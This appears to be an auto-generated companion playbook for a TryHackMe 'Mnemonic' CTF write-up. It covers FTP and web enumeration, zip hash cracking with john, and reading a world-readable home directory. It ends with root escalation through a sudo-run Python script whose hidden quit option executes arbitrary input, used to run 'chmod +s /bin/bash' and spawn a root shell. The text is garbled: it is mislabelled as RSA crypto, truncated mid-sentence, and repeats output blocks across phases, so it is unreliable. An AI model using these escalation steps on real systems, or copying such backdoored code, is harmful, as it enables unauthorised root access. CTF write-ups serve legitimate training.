# Mnemonic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-32FD8E34F95B0F1F`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Mnemonic/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Mnemonic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Mnemonic room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Mnemonic room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Mnemonic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- FTP on Port 21
- HTTP on Port 80
- HTTP on Port 80 (command 2)

## Tools

gobuster, feroxbuster, dirb, curl, wget, python, file, john, hydra, git

## Phases

### analysis: Background

I hope you have fun. Difficulty: Medium Overall difficulty for me: Easy Initial foothold: Easy Privilege Escalation: Easy

**Expected:** Hit me!

You need 1 things : hurry up

### analysis: FTP on Port 21

No anonymous login. Leave it for now.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# ftp $RHOSTS
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:nam): anonymous
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed

### analysis: HTTP on Port 80

http://{target_ip}/: Nothing in index.html. How about robots.txt? http://{target_ip}/robots.txt: Found /webmasters/ directory. Let's enumerate hidden directory via feroxbuster! Feroxbuster: The /webmasters/backups looks interesting... Let's use gobuster to find hidden file! Found backups.zip file! Let's wget that: Unzip it: Opps. It needs a password. We can crack that via zip2john and john: Found it! Unzip it again! Found FTP user name: ftpuser. And maybe james is the SSH username?? But we d

Documented artifact:
Test

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# feroxbuster -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,txt,bak,html -o ferox.txt
[...]
[####################] - 51s    23070/23070   447/s   http://{target_ip}/ 
[####################] - 1m     23070/23070   279/s   http://{target_ip}/webmasters 
[####################] - 1m     23070/23070   275/s   http://{target_ip}/webmasters/admin 
[####################] - 1m     23070/23070   283/s   http://{target_ip}/webmasters/backups
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# gobuster dir -u http://$RHOSTS/webmasters/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak,zip,7zip 
[...]
/backups.zip          (Status: 200) [Size: 409]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# unzip backups.zip 
Archive:  backups.zip
   creating: backups/
[backups.zip] backups/note.txt password: 
   <REDACTED_SECRET> backups/note.txt        incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# zip2john backups.zip > backups.hash
                                                                                                                         
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mne

### analysis: HTTP on Port 80 (command 2)

http://{target_ip}/: Nothing in index.html. How about robots.txt? http://{target_ip}/robots.txt: Found /webmasters/ directory. Let's enumerate hidden directory via feroxbuster! Feroxbuster: The /webmasters/backups looks interesting... Let's use gobuster to find hidden file! Found backups.zip file! Let's wget that: Unzip it: Opps. It needs a password. We can crack that via zip2john and john: Found it! Unzip it again! Found FTP user name: ftpuser. And maybe james is the SSH username?? But we d

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# curl http://$RHOSTS/robots.txt        
User-agent: *
Allow: / 
Disallow: /webmasters/*

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# feroxbuster -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,txt,bak,html -o ferox.txt
[...]
[####################] - 51s    23070/23070   447/s   http://{target_ip}/ 
[####################] - 1m     23070/23070   279/s   http://{target_ip}/webmasters 
[####################] - 1m     23070/23070   275/s   http://{target_ip}/webmasters/admin 
[####################] - 1m     23070/23070   283/s   http://{target_ip}/webmasters/backups
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# gobuster dir -u http://$RHOSTS/webmasters/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak,zip,7zip 
[...]
/backups.zip          (Status: 200) [Size: 409]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# unzip backups.zip 
Archive:  backups.zip
   creating: backups/
[backups.zip] backups/note.txt password: 
   <REDACTED_SECRET> backups/note.txt        incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# zip2john backups.zip > backups.hash
                                                                                                                         
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mne

### analysis: HTTP on Port 80 (command 3)

http://{target_ip}/: Nothing in index.html. How about robots.txt? http://{target_ip}/robots.txt: Found /webmasters/ directory. Let's enumerate hidden directory via feroxbuster! Feroxbuster: The /webmasters/backups looks interesting... Let's use gobuster to find hidden file! Found backups.zip file! Let's wget that: Unzip it: Opps. It needs a password. We can crack that via zip2john and john: Found it! Unzip it again! Found FTP user name: ftpuser. And maybe james is the SSH username?? But we d

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# wget http://$RHOSTS/webmasters/backups/backups.zip

┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# file backups.zip        
backups.zip: Zip archive data, at least v1.0 to extract, compression method=store

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# feroxbuster -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,txt,bak,html -o ferox.txt
[...]
[####################] - 51s    23070/23070   447/s   http://{target_ip}/ 
[####################] - 1m     23070/23070   279/s   http://{target_ip}/webmasters 
[####################] - 1m     23070/23070   275/s   http://{target_ip}/webmasters/admin 
[####################] - 1m     23070/23070   283/s   http://{target_ip}/webmasters/backups
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# gobuster dir -u http://$RHOSTS/webmasters/backups/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak,zip,7zip 
[...]
/backups.zip          (Status: 200) [Size: 409]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# unzip backups.zip 
Archive:  backups.zip
   creating: backups/
[backups.zip] backups/note.txt password: 
   <REDACTED_SECRET> backups/note.txt        incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# zip2john backups.zip > backups.hash
                                                                                                                         
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mne

### analysis: james to condor

In james home directory, there are 2 files: noteforjames.txt: 6450.txt: Not sure what's that, let's move on. In the /home directory, I found that user condor's home directory has a weird permission, which is world-readable. Although I can't cd into condor home directory, I can read stuff inside it via wildcard(*)! As you can see, there is a padding (=) in the cat output, which is in base64 encoding. Let's base64 decode it! user.txt: https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg: It's an i

Documented artifact:
@vill

james i found a new encryption İmage based name is Mnemonic  

I created the condor password. don't forget the beers on saturday

**Expected:** james@mnemonic:~$ ls
6450.txt  noteforjames.txt
...
5140656
354528
842004
1617534
465318
[...]
...
james@mnemonic:/home$ ls -lah
[...]
drwxr--r--  6 condor  condor  4.0K Jul 14  2020 condor
[...]

james@mnemonic:/home$ cd condor/
bash: cd: condor/: Permission denied
...
james i found a new encryption İmage based name is Mnemonic  

I created the condor password. don't forget the beers on saturday
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# wget https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# python3 /opt/Mnemonic/Mnemonic.py   
[...]
Access Code image file Path:/root/ctf/thm/ctf/Mnemonic/maxresdefault.jpg
File exists and is readable

Processing:0.txt'dir.

*************** PROCESS COMPLETED ***************
Image Analysis Completed Successfully. Your Special Code:
[1804052473695455217124029063427591076485887232167160486282956460768481...]

(1) ENCRYPT (2) DECRYPT
...
>>>>2
ENCRYPT Message to file Path'

Please enter the file Path:/root/ctf/thm/ctf/Mnemonic/6540.txt

{Redacted}
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# ssh condor@$RHOSTS -p 1337
condor@{target_ip}'s password: 
<REDACTED_SECRET>
condor@mnemonic:~$ who

### analysis: james to condor (command 2)

In james home directory, there are 2 files: noteforjames.txt: 6450.txt: Not sure what's that, let's move on. In the /home directory, I found that user condor's home directory has a weird permission, which is world-readable. Although I can't cd into condor home directory, I can read stuff inside it via wildcard(*)! As you can see, there is a padding (=) in the cat output, which is in base64 encoding. Let's base64 decode it! user.txt: https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg: It's an i

Documented artifact:
james@mnemonic:/home$ cat condor/*
cat: 'condor/aHR0cHM6Ly9pLnl0aW1nLmNvbS92aS9LLTk2Sm1DMkFrRS9tYXhyZXNkZWZhdWx0LmpwZw==': Permission denied
cat: 'condor/'\''<REDACTED_FLAG>cxYzAxfQ=='\''': Permission denied

**Expected:** james@mnemonic:~$ ls
6450.txt  noteforjames.txt
...
5140656
354528
842004
1617534
465318
[...]
...
james@mnemonic:/home$ ls -lah
[...]
drwxr--r--  6 condor  condor  4.0K Jul 14  2020 condor
[...]

james@mnemonic:/home$ cd condor/
bash: cd: condor/: Permission denied
...
james i found a new encryption İmage based name is Mnemonic  

I created the condor password. don't forget the beers on saturday
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# wget https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# python3 /opt/Mnemonic/Mnemonic.py   
[...]
Access Code image file Path:/root/ctf/thm/ctf/Mnemonic/maxresdefault.jpg
File exists and is readable

Processing:0.txt'dir.

*************** PROCESS COMPLETED ***************
Image Analysis Completed Successfully. Your Special Code:
[1804052473695455217124029063427591076485887232167160486282956460768481...]

(1) ENCRYPT (2) DECRYPT
...
>>>>2
ENCRYPT Message to file Path'

Please enter the file Path:/root/ctf/thm/ctf/Mnemonic/6540.txt

{Redacted}
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# ssh condor@$RHOSTS -p 1337
condor@{target_ip}'s password: 
<REDACTED_SECRET>
condor@mnemonic:~$ who

### analysis: james to condor (command 3)

In james home directory, there are 2 files: noteforjames.txt: 6450.txt: Not sure what's that, let's move on. In the /home directory, I found that user condor's home directory has a weird permission, which is world-readable. Although I can't cd into condor home directory, I can read stuff inside it via wildcard(*)! As you can see, there is a padding (=) in the cat output, which is in base64 encoding. Let's base64 decode it! user.txt: https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg: It's an i

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# echo "aHR0cHM6Ly9pLnl0aW1nLmNvbS92aS9LLTk2Sm1DMkFrRS9tYXhyZXNkZWZhdWx0LmpwZw==" | base64 -d
https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg

**Expected:** james@mnemonic:~$ ls
6450.txt  noteforjames.txt
...
5140656
354528
842004
1617534
465318
[...]
...
james@mnemonic:/home$ ls -lah
[...]
drwxr--r--  6 condor  condor  4.0K Jul 14  2020 condor
[...]

james@mnemonic:/home$ cd condor/
bash: cd: condor/: Permission denied
...
james i found a new encryption İmage based name is Mnemonic  

I created the condor password. don't forget the beers on saturday
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# wget https://i.ytimg.com/vi/K-96JmC2AkE/maxresdefault.jpg
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# python3 /opt/Mnemonic/Mnemonic.py   
[...]
Access Code image file Path:/root/ctf/thm/ctf/Mnemonic/maxresdefault.jpg
File exists and is readable

Processing:0.txt'dir.

*************** PROCESS COMPLETED ***************
Image Analysis Completed Successfully. Your Special Code:
[1804052473695455217124029063427591076485887232167160486282956460768481...]

(1) ENCRYPT (2) DECRYPT
...
>>>>2
ENCRYPT Message to file Path'

Please enter the file Path:/root/ctf/thm/ctf/Mnemonic/6540.txt

{Redacted}
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Mnemonic]
└─# ssh condor@$RHOSTS -p 1337
condor@{target_ip}'s password: 
<REDACTED_SECRET>
condor@mnemonic:~$ who

### analysis: condor to root

Sudo permission: User condor can run python3 /bin/examplecode.py as root! /bin/examplecode.py: Let's break it down: Option1: Run ip a command, which shows network connections Option2: Run ifconfig command, which shows network interfaces Option3: Run ip route show command, which shows all the routes Option4: Run cat /etc/os-release command, which shows the kernel version Option5: Run shutdown now command, which shutdown the machine, NOT spawning a root shell Option6: Run date command, which shows

```py
#!/usr/bin/python3
import os
import time
import sys
def text(): #text print
	print("""

	------------information systems script beta--------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	----------------@author villwocki------------------""")
	time.sleep(2)
	print("\nRunning...")
	time.sleep(2)
	os.system(command="clear")
	main()

def main():
	info()
	while True:
		select = int(input("\nSelect:"))
		if select == 1:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="ip a")
			print("Main Menü press '0' ")
			print(x)
		if select == 2:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="ifconfig")
			print(x)
		if select == 3:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="ip route show")
			print(x)
		if select == 4:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="cat /etc/os-release")
			print(x)
		if select == 0: 
			time.sleep(1)
			ex = str(input("are you sure you want to quit ? yes : "))
			if ex == ".":
				print(os.system(input("\nRunning....")))
			if ex == "yes " or "y":
				sys.exit()     
		if select == 5: #root
			time.sleep(1)
			print("\nRunning")
			time.sleep(2)
			print(".......")
			time.sleep(2)
			print("System rebooting....")
			time.sleep(2)
			x = os.system(command="shutdown now")
			print(x)
		if select == 6:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="date")
			print(x)
		if select == 7:
			time.sleep(1)
			print("\nRunning")
			time.sleep(1)
			x = os.system(command="rm -r /tmp/*")
			print(x)
def info(): #info print function
	print("""

	#Network Connections   [1]

	#Show İfconfig         [2]

	#Show ip route         [3]

	#Show Os-release       [4]

        #Root Shell Spawn      [5]           

        #Print date            [6]

	#Exit                  [0]

	""")

def run(): # run function 
	text()

run()
```

**Expected:** condor@mnemonic:~$ sudo -l
[sudo] password for condor: 
Matching Defaults entries for condor on mnemonic:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User condor may run the following commands on mnemonic:
    (ALL : ALL) /usr/bin/python3 /bin/examplecode.py
...
condor@mnemonic:~$ ls -lah /bin/examplecode.py 
-rw-r--r-- 1 root root 2.3K Jul 15  2020 /bin/examplecode.py
...
condor@mnemonic:~$ sudo /usr/bin/python3 /bin/examplecode.py 
[...]
Select:0
are you sure you want to quit ? yes : .

Running....chmod +s /bin/bash
0

condor@mnemonic:~$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
condor@mnemonic:~$ /bin/bash -p

bash-4.4# whoami;hostname;id;ip a
root
mnemonic
uid=1002(condor) gid=1002(condor) euid=0(root) egid=0(root) groups=0(root),1002(condor)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:dc:66:fa:04:11 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3079sec preferred_lft 3079sec
    inet6 fe80::dc:66ff:fefa:411/64 scope link 
       vali

### analysis: condor to root (command 2)

Sudo permission: User condor can run python3 /bin/examplecode.py as root! /bin/examplecode.py: Let's break it down: Option1: Run ip a command, which shows network connections Option2: Run ifconfig command, which shows network interfaces Option3: Run ip route show command, which shows all the routes Option4: Run cat /etc/os-release command, which shows the kernel version Option5: Run shutdown now command, which shutdown the machine, NOT spawning a root shell Option6: Run date command, which shows

```py
if select == 0: 
	time.sleep(1)
	ex = str(input("are you sure you want to quit ? yes : "))
	if ex == ".":
        print(os.system(input("\nRunning....")))
	if ex == "yes " or "y":
	   sys.exit()
```

**Expected:** condor@mnemonic:~$ sudo -l
[sudo] password for condor: 
Matching Defaults entries for condor on mnemonic:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User condor may run the following commands on mnemonic:
    (ALL : ALL) /usr/bin/python3 /bin/examplecode.py
...
condor@mnemonic:~$ ls -lah /bin/examplecode.py 
-rw-r--r-- 1 root root 2.3K Jul 15  2020 /bin/examplecode.py
...
condor@mnemonic:~$ sudo /usr/bin/python3 /bin/examplecode.py 
[...]
Select:0
are you sure you want to quit ? yes : .

Running....chmod +s /bin/bash
0

condor@mnemonic:~$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash
...
condor@mnemonic:~$ /bin/bash -p

bash-4.4# whoami;hostname;id;ip a
root
mnemonic
uid=1002(condor) gid=1002(condor) euid=0(root) egid=0(root) groups=0(root),1002(condor)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:dc:66:fa:04:11 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3079sec preferred_lft 3079sec
    inet6 fe80::dc:66ff:fefa:411/64 scope link 
       vali

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Mnemonic/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Mnemonic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
